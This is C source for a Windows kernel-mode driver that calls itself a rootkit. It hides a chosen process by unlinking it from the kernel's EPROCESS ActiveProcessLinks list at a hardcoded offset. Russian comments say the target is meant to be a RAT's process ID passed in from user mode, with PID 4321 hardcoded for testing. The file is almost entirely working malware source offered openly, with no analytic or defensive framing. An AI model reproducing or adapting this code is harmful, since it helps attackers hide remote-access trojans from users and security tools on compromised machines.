#include <ntddk.h>

#define ACTIVE_PROCESS_LINKS_OFFSET 0x448 

ULONG g_HidePid = 0;

VOID UnloadDriver(PDRIVER_OBJECT DriverObject) {
    DbgPrint("[Rootkit] Unloaded.\n");
}

NTSTATUS HideProcess() {
    PEPROCESS current_proc = PsGetCurrentProcess();
    PLIST_ENTRY list_entry = (PLIST_ENTRY)((ULONG_PTR)current_proc + ACTIVE_PROCESS_LINKS_OFFSET);
    PLIST_ENTRY next_entry = list_entry->Flink;

    while (next_entry != list_entry) {
        PEPROCESS target_proc = (PEPROCESS)((ULONG_PTR)next_entry - ACTIVE_PROCESS_LINKS_OFFSET);
        ULONG current_pid = (ULONG)(ULONG_PTR)PsGetProcessId(target_proc);

        // В реальной работе сюда надо передавать PID RAT из user-mode
        if (current_pid == g_HidePid) {
            PLIST_ENTRY blink = next_entry->Blink;
            PLIST_ENTRY flink = next_entry->Flink;
            blink->Flink = flink;
            flink->Blink = blink;
            DbgPrint("[Rootkit] Process PID %lu hidden.\n", current_pid);
            return STATUS_SUCCESS;
        }
        next_entry = next_entry->Flink;
    }
    return STATUS_NOT_FOUND;
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    DriverObject->DriverUnload = UnloadDriver;
    DbgPrint("[Rootkit] Loaded in Ring 0.\n");
    
    g_HidePid = 4321; // Для теста: скрывает процесс с этим PID
    
    HideProcess();
    return STATUS_SUCCESS;
}
